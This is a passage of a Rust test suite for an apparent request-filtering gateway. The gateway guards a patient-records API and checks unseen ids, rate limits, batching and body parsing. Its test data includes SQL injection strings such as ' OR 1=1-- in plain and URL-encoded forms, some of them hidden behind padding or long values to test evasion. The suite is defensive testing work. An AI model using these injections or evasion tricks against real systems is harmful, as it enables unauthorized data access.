        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_repeated_body_key_judges_each_of_its_values() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        judge.observe(&site, &list_response("alice", 0));
        // The origin may read the first `patient` and the gateway the last. The last one was
        // shown to this session, the first one never was: the first still goes to Jev.
        let first_unseen = RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            method: "POST",
            content_type: Some("application/json"),
            body: br#"{"patient":"42","patient":"7"}"#,
            ..get("/api/orders", None, Some("alice"), 1_000)
        };
        let verdict = judge.judge(&site, &first_unseen).await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 1);
        assert!(fake.sent.lock().unwrap()[0].contains(r#""value":"42""#));
        // The other order: the first one was shown, the last one never was.
        let last_unseen = RequestFacts {
            body: br#"{"patient":"7","patient":"42"}"#,
            ..first_unseen
        };
        let verdict = judge.judge(&site, &last_unseen).await;
        assert!(!verdict.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn a_session_learned_on_one_site_does_not_serve_another() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let clinic = other_site();
        judge.observe(&emr, &list_response("alice", 0));
        let known = judge
            .judge(&emr, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert_eq!(known.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        // The credential has a session on the other site too, which has never shown this id.
        confirm(&judge, &clinic, "alice");
        let unseen = judge
            .judge(&clinic, &get("/api/patients/7", None, Some("alice"), 1_000))
            .await;
        assert!(!unseen.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn an_address_context_learned_on_one_site_is_not_used_on_another() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let emr = site(r#","mode":"enforce""#);
        let clinic = other_site();
        // A sign-up page of the first site shows a new id to this client, which has no credential.
        judge.observe(
            &emr,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "10.0.0.9",
                ..list_response("unused", 0)
            },
        );
        let sign_up = get("/api/patients", Some("id=7"), None, 1_000);
        let shown = judge.judge(&emr, &sign_up).await;
        assert!(shown.forward);
        assert_eq!(shown.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 0);
        // The other site showed this client nothing.
        let other = judge.judge(&clinic, &sign_up).await;
        assert!(!other.forward);
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn an_entry_request_is_judged_against_what_its_address_was_shown() {
        let fake = FakeJev::new();
        fake.answer("DENY", "BENIGN");
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        // A sign-up page: no credential yet, the origin shows the new id.
        let sign_up = |client| RequestFacts {
            route: None,
            request_headers: &[],
            method_overrides: &[],
            body_over_limit: false,
            headers: &[],
            client,
            ..get("/api/patients", Some("id=7"), None, 5_000)
        };
        let blind = judge.judge(&site, &sign_up("10.0.0.9")).await;
        assert!(!blind.forward, "an id nobody showed this address");
        assert_eq!(fake.calls(), 1);
        judge.observe(
            &site,
            &Observation {
                route: None,
                request_id: RID,
                unread: None,
                would_block: false,
                credential: None,
                client: "10.0.0.9",
                ..list_response("unused", 1_000)
            },
        );
        let shown = judge.judge(&site, &sign_up("10.0.0.9")).await;
        assert!(shown.forward);
        assert_eq!(shown.record.decision_path, DecisionPath::FastAllow);
        assert_eq!(fake.calls(), 1);
        // Another address was shown nothing.
        let other = judge.judge(&site, &sign_up("10.0.0.2")).await;
        assert!(!other.forward);
        assert_eq!(fake.calls(), 2);
    }

    #[tokio::test]
    async fn c5_calls_beyond_the_session_limit_are_refused_with_429() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let site = site(r#","mode":"enforce""#);
        confirm(&judge, &site, "alice");
        for index in 0..SESSION_CALLS_PER_MINUTE {
            let query = format!("q=v{index}x");
            assert!(
                judge
                    .judge(
                        &site,
                        &get("/api/search", Some(&query), Some("alice"), 1_000)
                    )
                    .await
                    .forward
            );
        }
        let over = judge
            .judge(
                &site,
                &get("/api/search", Some("q=over1x"), Some("alice"), 2_000),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(over.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            over.record.jev.unwrap().failure.as_deref(),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), SESSION_CALLS_PER_MINUTE as usize);
        let later = judge
            .judge(
                &site,
                &get("/api/search", Some("q=later1x"), Some("alice"), 62_000),
            )
            .await;
        assert!(later.forward);
    }

    #[tokio::test]
    async fn a_spent_call_limit_is_refused_with_429_whatever_the_site_allows() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer("DENY", "ATTACK");
        let lenient = site(r#","mode":"enforce","on_jev_unavailable":"allow""#);
        confirm(&judge, &lenient, "mallory");
        for index in 0..SESSION_CALLS_PER_MINUTE {
            let query = format!("q=junk{index}%27");
            let _ = judge
                .judge(
                    &lenient,
                    &get("/api/records", Some(&query), Some("mallory"), 1_000),
                )
                .await;
        }
        assert_eq!(fake.calls(), SESSION_CALLS_PER_MINUTE as usize);
        let over = judge
            .judge(
                &lenient,
                &get(
                    "/api/patients/8",
                    Some("q=%27%20OR%201%3D1--"),
                    Some("mallory"),
                    1_500,
                ),
            )
            .await;
        assert!(!over.forward);
        assert_eq!(over.refuse_status, 429);
        assert_eq!(over.record.outcome, Outcome::Blocked);
        assert_eq!(over.record.decision_path, DecisionPath::JevUnavailable);
        assert_eq!(over.record.trace.refused.as_deref(), Some("rate_limited"));
        assert_eq!(
            over.record
                .jev
                .as_ref()
                .and_then(|jev| jev.failure.as_deref()),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), SESSION_CALLS_PER_MINUTE as usize);
    }

    #[tokio::test]
    async fn a_spent_call_limit_is_only_a_would_block_in_observe_mode() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let observing = site(r#","on_jev_unavailable":"allow""#);
        confirm(&judge, &observing, "mallory");
        for index in 0..SESSION_CALLS_PER_MINUTE {
            let query = format!("q=junk{index}x");
            let _ = judge
                .judge(
                    &observing,
                    &get("/api/records", Some(&query), Some("mallory"), 1_000),
                )
                .await;
        }
        let over = judge
            .judge(
                &observing,
                &get("/api/records", Some("q=over1x"), Some("mallory"), 1_500),
            )
            .await;
        assert!(over.forward);
        assert_eq!(over.record.outcome, Outcome::WouldBlock);
        assert_eq!(over.record.decision_path, DecisionPath::JevUnavailable);
        assert!(over.record.trace.refused.is_none());
        assert_eq!(
            over.record
                .jev
                .as_ref()
                .and_then(|jev| jev.failure.as_deref()),
            Some("JEV_CALL_LIMIT")
        );
        assert_eq!(fake.calls(), SESSION_CALLS_PER_MINUTE as usize);
    }

    /// A survey whose answers alone need more than the 8 KiB a `state` may hold.
    fn oversized_survey() -> String {
        let answers: Vec<String> = (0..120)
            .map(|index| {
                format!(
                    "\"answer_{index}\":\"This is a perfectly ordinary sentence number {index} typed by a user.\""
                )
            })
            .collect();
        format!("{{{},\"done\":\"1\"}}", answers.join(","))
    }

    /// A survey request of `alice`, sent with a JSON body.
    fn survey_request(body: &[u8], now_ms: u64) -> RequestFacts<'_> {
        RequestFacts {
            method: "POST",
            content_type: Some("application/json"),
            body,
            ..get("/api/survey", None, Some("alice"), now_ms)
        }
    }

    /// [`oversized_survey`] with its last answer set to `last`, so a marker lands in the last batch.
    fn survey_ending_with(last: &str) -> String {
        oversized_survey().replace("\"done\":\"1\"", &format!("\"done\":\"{last}\""))
    }

    #[tokio::test]
    async fn a_large_survey_is_judged_in_batches_and_allowed_when_every_batch_allows() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let body = oversized_survey();
        let lenient = site(r#","mode":"enforce","on_jev_unavailable":"allow""#);
        confirm(&judge, &lenient, "alice");
        let verdict = judge
            .judge(&lenient, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert!(fake.calls() >= 2, "{} calls", fake.calls());
        let jev = verdict.record.jev.as_ref().unwrap();
        assert_eq!(jev.batches, u16::try_from(fake.calls()).ok());
        assert_eq!(
            jev.batch,
            Some(1),
            "all allow: the first batch is the least assured"
        );
        assert!(jev.failure.is_none());
    }

    #[tokio::test]
    async fn a_large_request_counts_once_against_the_call_limit() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let limited = site(r#","mode":"enforce","advanced":{"session_calls_per_minute":1}"#);
        confirm(&judge, &limited, "alice");
        let body = oversized_survey();
        let first = judge
            .judge(&limited, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(first.forward);
        assert!(fake.calls() >= 2);
        let next = judge
            .judge(
                &limited,
                &get("/api/search", Some("q=next1x"), Some("alice"), 1_500),
            )
            .await;
        assert!(!next.forward);
        assert_eq!(next.refuse_status, 429);
        assert_eq!(next.record.trace.refused.as_deref(), Some("rate_limited"));
    }

    #[tokio::test]
    async fn an_injection_past_the_first_piece_of_a_long_value_is_sent_and_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked("OR 1=1", "ALLOW", "ATTACK");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let query = format!("comment={}%27%20OR%201%3D1--", "A".repeat(600));
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/comments", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert!(fake.sent().iter().any(|body| body.contains("OR 1=1")));
    }

    #[tokio::test]
    async fn one_denying_batch_refuses_the_request_and_the_record_shows_that_batch() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked("DENY_HERE", "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let body = survey_ending_with("DENY_HERE");
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let jev = verdict.record.jev.as_ref().unwrap();
        let batches = jev.batches.unwrap();
        assert!(batches >= 2);
        assert_eq!(
            jev.batch,
            Some(batches),
            "the last batch holds the denied value"
        );
        assert!(
            jev.state
                .as_deref()
                .unwrap_or_default()
                .contains("DENY_HERE")
        );
        assert_eq!(jev.conclusion, Some(Conclusion::Deny));
    }

    #[tokio::test]
    async fn a_timed_out_batch_follows_the_site_policy_and_a_denial_in_another_batch_wins() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.fail_marked("TIMEOUT_HERE", JevFailure::Timeout);
        let lenient = site(r#","mode":"enforce","on_jev_unavailable":"allow""#);
        let strict = site(r#","mode":"enforce""#);
        confirm(&judge, &lenient, "alice");
        let body = survey_ending_with("TIMEOUT_HERE");
        let survey = survey_request(body.as_bytes(), 1_000);
        let forwarded = judge.judge(&lenient, &survey).await;
        assert!(forwarded.forward);
        assert_eq!(forwarded.record.outcome, Outcome::Unjudged);
        let jev = forwarded.record.jev.as_ref().unwrap();
        assert_eq!(jev.failure.as_deref(), Some("JEV_TIMEOUT"));
        assert_eq!(
            jev.batch, jev.batches,
            "the timed out batch is the last one"
        );
        let refused = judge.judge(&strict, &survey).await;
        assert!(!refused.forward);
        assert_eq!(refused.refuse_status, 403);
        // A denial in the first batch wins over the timeout in the last one.
        fake.answer_marked("DENY_HERE", "DENY", "BENIGN");
        let both = oversized_survey()
            .replace("\"done\":\"1\"", "\"done\":\"TIMEOUT_HERE\"")
            .replace("number 0 typed", "DENY_HERE number 0 typed");
        let verdict = judge
            .judge(&lenient, &survey_request(both.as_bytes(), 2_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let shown = verdict.record.jev.as_ref().unwrap();
        assert!(
            shown
                .state
                .as_deref()
                .unwrap_or_default()
                .contains("DENY_HERE")
        );
    }

    #[tokio::test]
    async fn a_timed_out_call_is_sent_again_and_its_answer_decides() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let strict = site(r#","mode":"enforce""#);
        confirm(&judge, &strict, "alice");
        fake.fail_next(JevFailure::Timeout);
        let verdict = judge
            .judge(&strict, &get("/api/patients/D4411", None, Some("alice"), 0))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), JEV_TIMEOUT_ATTEMPTS);
    }

    #[tokio::test]
    async fn a_call_that_times_out_twice_is_unavailable_and_not_sent_a_third_time() {
        let fake = FakeJev::new();
        fake.fail(JevFailure::Timeout);
        let judge = judge(&fake);
        let strict = site(r#","mode":"enforce""#);
        confirm(&judge, &strict, "alice");
        let verdict = judge
            .judge(&strict, &get("/api/patients/D4411", None, Some("alice"), 0))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevUnavailable);
        assert_eq!(
            verdict.record.jev.as_ref().unwrap().failure.as_deref(),
            Some("JEV_TIMEOUT")
        );
        assert_eq!(fake.calls(), JEV_TIMEOUT_ATTEMPTS);
    }

    #[tokio::test]
    async fn a_failure_other_than_a_timeout_is_not_sent_again() {
        let fake = FakeJev::new();
        fake.fail(JevFailure::Transport);
        let judge = judge(&fake);
        let strict = site(r#","mode":"enforce""#);
        confirm(&judge, &strict, "alice");
        let verdict = judge
            .judge(&strict, &get("/api/patients/D4411", None, Some("alice"), 0))
            .await;
        assert!(!verdict.forward);
        assert_eq!(
            verdict.record.jev.as_ref().unwrap().failure.as_deref(),
            Some("JEV_TRANSPORT")
        );
        assert_eq!(fake.calls(), 1);
    }

    #[tokio::test]
    async fn a_split_request_with_one_batch_timed_out_once_is_allowed_and_counts_every_send() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let strict = site(r#","mode":"enforce""#);
        confirm(&judge, &strict, "alice");
        // Twenty-five values of 2000 characters split into more than eight batches. The marker
        // sits in one value, so one batch times out on its first attempt only.
        let fields: Vec<String> = (0..25)
            .map(|n| {
                let filler = "x ".repeat(1_000);
                let value = if n == 12 {
                    format!("ONCE_HERE {filler}")
                } else {
                    filler
                };
                format!("\"f{n}\":\"{value}\"")
            })
            .collect();
        let body = format!("{{{}}}", fields.join(","));
        fake.fail_once_marked("ONCE_HERE", JevFailure::Timeout);
        let verdict = judge
            .judge(&strict, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        let jev = verdict.record.jev.as_ref().unwrap();
        let batches = usize::from(jev.batches.unwrap());
        assert!(batches > JEV_PARALLEL_MAX, "{batches} batches");
        assert_eq!(fake.calls(), batches + 1, "one batch was sent twice");
        let sent: u32 = fake
            .sent()
            .iter()
            .map(|sent| u32::try_from(sent.len()).unwrap())
            .sum();
        assert_eq!(jev.request_bytes, Some(sent));
    }

    #[tokio::test]
    async fn batches_are_asked_together_and_never_more_than_eight_at_once() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // Words are inert and never reach the state, so each value has spaces: 2000 characters.
        // Twenty-five of them stay under the 64 KiB the body is parsed up to.
        let fields: Vec<String> = (0..25)
            .map(|n| format!("\"f{n}\":\"{}\"", "x ".repeat(1_000)))
            .collect();
        let body = format!("{{{}}}", fields.join(","));
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward);
        let batches = usize::from(verdict.record.jev.as_ref().unwrap().batches.unwrap());
        assert!(batches > JEV_PARALLEL_MAX, "{batches} batches");
        assert_eq!(fake.calls(), batches);
        assert_eq!(fake.peak(), JEV_PARALLEL_MAX);
    }

    #[tokio::test]
    async fn a_request_allowed_in_batches_is_served_from_the_cache_next_time() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let body = oversized_survey();
        let survey = survey_request(body.as_bytes(), 1_000);
        assert!(judge.judge(&enforced, &survey).await.forward);
        let calls = fake.calls();
        assert!(calls >= 2);
        let again = judge.judge(&enforced, &survey).await;
        assert!(again.forward);
        assert_eq!(again.record.decision_path, DecisionPath::CachedAllow);
        assert_eq!(fake.calls(), calls);
    }

    /// The `request.values` of one prompt sent to Jev, as JSON.
    fn sent_values(sent: &str) -> Vec<serde_json::Value> {
        let body: serde_json::Value = serde_json::from_str(sent).expect("the prompt is JSON");
        body["state"]["request"]["values"]
            .as_array()
            .cloned()
            .unwrap_or_default()
    }

    #[tokio::test]
    async fn the_largest_body_of_distinct_short_numbers_takes_sixteen_batches_and_leaves_the_rest_out()
     {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // Ten thousand distinct numbers, about 47.7 KiB: every number is a value of its own.
        let numbers: Vec<String> = (0..10_000).map(|n| n.to_string()).collect();
        let body = format!("[{}]", numbers.join(","));
        assert!(body.len() <= 48 * 1024, "{} bytes", body.len());
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        // The 16-batch budget (docs/02 section 2.4) judges the first sixteen batches. The rest is
        // left out: the request is allowed, but the allow is not kept for the cache.
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        let jev = verdict.record.jev.as_ref().expect("the request was judged");
        assert_eq!(
            jev.batches,
            u16::try_from(crate::state::JEV_BATCHES_MAX).ok()
        );
        assert_eq!(fake.calls(), crate::state::JEV_BATCHES_MAX);
        assert!(jev.left_out.is_some_and(|left| left > 0));
        let calls = fake.calls();
        let again = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_500))
            .await;
        assert!(again.forward);
        assert_eq!(
            fake.calls(),
            2 * calls,
            "a partly judged request is judged again"
        );
    }

    /// Ten thousand distinct numbers as a JSON array: more values than sixteen batches hold.
    fn many_numbers() -> String {
        let numbers: Vec<String> = (0..10_000).map(|n| n.to_string()).collect();
        format!("[{}]", numbers.join(","))
    }

    #[tokio::test]
    async fn a_route_usually_large_keeps_the_allow_past_the_budget() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        // Only another route is learned as usually small, so `/api/survey` keeps batch 9's allow.
        let enforced = site(r#","mode":"enforce","objects":{"small_bodies":["/api/other"]}"#);
        confirm(&judge, &enforced, "alice");
        let body = many_numbers();
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        let jev = verdict.record.jev.as_ref().expect("the request was judged");
        assert!(jev.left_out.is_some_and(|left| left > 0));
        // A partly judged allow is not a normal allow, so the learner does not count its body.
        assert!(verdict.record.trace.partly_judged);
        assert_eq!(fake.calls(), crate::state::JEV_BATCHES_MAX);
    }

    #[tokio::test]
    async fn a_route_usually_small_burst_is_forwarded_and_logged_by_default() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        // Refusal is off by default: Jev judges the batches it can send, as batch 9 does, and the
        // request is forwarded and logged as would_block, even in enforce mode (docs/02 section 2.4).
        let enforced = site(r#","mode":"enforce","objects":{"small_bodies":["/api/survey"]}"#);
        confirm(&judge, &enforced, "alice");
        let body = many_numbers();
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert_eq!(verdict.refuse_status, 0);
        assert_eq!(verdict.record.outcome, Outcome::WouldBlock);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevUnavailable);
        assert!(verdict.record.trace.partly_judged);
        let jev = verdict
            .record
            .jev
            .as_ref()
            .expect("the record keeps the Jev part");
        assert_eq!(jev.failure.as_deref(), Some("JEV_STATE_TOO_LARGE"));
        assert!(jev.left_out.is_some_and(|left| left > 0));
        assert_eq!(fake.calls(), crate::state::JEV_BATCHES_MAX);
    }

    #[tokio::test]
    async fn a_route_usually_small_refuses_a_burst_past_the_budget_without_a_call() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(
            r#","mode":"enforce","objects":{"small_bodies":["/api/survey"],"learning":{"over_budget_bodies":"refuse"}}"#,
        );
        confirm(&judge, &enforced, "alice");
        let body = many_numbers();
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevUnavailable);
        let jev = verdict
            .record
            .jev
            .as_ref()
            .expect("the record keeps the Jev part");
        assert_eq!(jev.failure.as_deref(), Some("JEV_STATE_TOO_LARGE"));
        assert!(jev.left_out.is_some_and(|left| left > 0));
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn a_listed_route_keeps_the_allow_once_learning_is_off() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(
            r#","mode":"enforce","objects":{"small_bodies":["/api/survey"],"learning":{"auto_learn":false}}"#,
        );
        confirm(&judge, &enforced, "alice");
        let body = many_numbers();
        let verdict = judge
            .judge(&enforced, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward, "{:?}", verdict.record.decision_path);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevAllow);
        assert_eq!(fake.calls(), crate::state::JEV_BATCHES_MAX);
    }

    #[tokio::test]
    async fn a_route_usually_small_is_only_recorded_in_observe_mode() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let observed = site(
            r#","mode":"observe","objects":{"small_bodies":["/api/survey"],"learning":{"over_budget_bodies":"refuse"}}"#,
        );
        confirm(&judge, &observed, "alice");
        let body = many_numbers();
        let verdict = judge
            .judge(&observed, &survey_request(body.as_bytes(), 1_000))
            .await;
        assert!(verdict.forward);
        assert_eq!(verdict.record.outcome, Outcome::WouldBlock);
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn two_thousand_five_hundred_unseen_references_are_refused_before_any_call() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // Each id is a reference the session never saw. Sixteen batches cannot hold them all, so the
        // request is refused with 403 and nothing is sent (docs/02 section 2.4).
        let query = (0..2_500)
            .map(|n| format!("patient_id={}", 1_000 + n))
            .collect::<Vec<_>>()
            .join("&");
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/records", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.refuse_status, 403);
        assert_eq!(
            verdict
                .record
                .jev
                .as_ref()
                .and_then(|jev| jev.failure.as_deref()),
            Some("JEV_STATE_TOO_LARGE")
        );
        assert_eq!(fake.calls(), 0);
    }

    #[tokio::test]
    async fn an_unseen_reference_behind_ten_thousand_short_parameters_is_sent_first_and_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let mut pairs: Vec<String> = (0..10_000).map(|n| format!("k{n}=v{n}")).collect();
        pairs.push("patient_id=8".to_owned());
        let query = pairs.join("&");
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/records", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        // The reference is a value Jev must judge, so it leads the batches, and it is in the first.
        let first = fake.sent().into_iter().next().unwrap_or_default();
        assert!(sent_values(&first).iter().any(|item| {
            item["at"] == "query.patient_id" && item["kind"] == "reference" && item["value"] == "8"
        }));
    }

    #[tokio::test]
    async fn probe_e3_an_unseen_id_behind_two_hundred_inert_parameters_is_sent_and_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        fake.answer_marked("OR 1=1", "ALLOW", "ATTACK");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The padding is inert and is not sent; the id and the injection behind it are.
        let padding: String = (0..200)
            .map(|n| format!("f{n}=x&"))
            .collect::<Vec<_>>()
            .concat();
        let query = format!("{padding}patient_id=8&q=%27%20OR%201%3D1--");
        let verdict = judge
            .judge(
                &enforced,
                &get("/api/records", Some(query.as_str()), Some("alice"), 1_000),
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "query.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
        assert!(sent.iter().any(|body| body.contains("OR 1=1")));
    }

    #[tokio::test]
    async fn probe_e4_a_multipart_form_sends_its_fields_as_values_and_is_not_truncated() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked("OR 1=1", "ALLOW", "ATTACK");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let filler = "A".repeat(600);
        let body = format!(
            "--b\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n{filler}\r\n\
             --b\r\nContent-Disposition: form-data; name=\"patient_id\"\r\n\r\n8\r\n\
             --b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n' OR 1=1--\r\n--b--\r\n"
        );
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("multipart/form-data; boundary=b"),
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body)
                .iter()
                .any(|item| item["at"] == "body.patient_id" && item["value"] == "8")
        }));
        assert!(sent.iter().any(|body| {
            sent_values(body)
                .iter()
                .any(|item| item["value"] == "' OR 1=1--")
        }));
        for body in &sent {
            let prompt: serde_json::Value = serde_json::from_str(body).expect("the prompt is JSON");
            assert_eq!(prompt["state"]["request"]["truncated"], json!(false));
        }
    }

    #[tokio::test]
    async fn probe_e4_a_text_plain_json_body_sends_its_id_as_a_reference() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: Some("text/plain"),
                    body: br#"{"patient_id":8}"#,
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert!(fake.sent().iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
    }

    #[tokio::test]
    async fn a_body_with_no_type_that_is_a_form_sends_its_id_and_the_unseen_id_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The id comes after 600 characters of a value. Read as fields, it is a reference of its own,
        // not a piece of a long input (docs/01 section 1.3).
        let body = format!("note={}&patient_id=8", "A".repeat(600));
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: None,
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        let sent = fake.sent();
        assert!(sent.iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8"
            })
        }));
        for body in &sent {
            let prompt: serde_json::Value = serde_json::from_str(body).expect("the prompt is JSON");
            assert_eq!(prompt["state"]["request"]["truncated"], json!(false));
        }
    }

    #[tokio::test]
    async fn a_typeless_form_padded_with_blanks_sends_its_id_under_its_trimmed_name() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
        fake.answer_marked(r#""value":"8 ""#, "DENY", "BENIGN");
        let enforced = site(r#","mode":"enforce""#);
        confirm(&judge, &enforced, "alice");
        // The body has blanks at its ends, and its shape is that of a form once they are gone. An
        // origin that takes the blanks off the name reads the id as patient_id, so it is a reference
        // there. The value keeps its blank, as it is in the body.
        let body = " patient_id=8 ";
        let verdict = judge
            .judge(
                &enforced,
                &RequestFacts {
                    method: "POST",
                    content_type: None,
                    body: body.as_bytes(),
                    ..get("/api/records", None, Some("alice"), 1_000)
                },
            )
            .await;
        assert!(!verdict.forward);
        assert_eq!(verdict.record.decision_path, DecisionPath::JevDeny);
        assert!(fake.sent().iter().any(|body| {
            sent_values(body).iter().any(|item| {
                item["at"] == "body.patient_id"
                    && item["kind"] == "reference"
                    && item["value"] == "8 "
            })
        }));
    }

    #[tokio::test]
    async fn a_multipart_mixed_body_sends_its_id_and_the_unseen_id_is_refused() {
        let fake = FakeJev::new();
        let judge = judge(&fake);
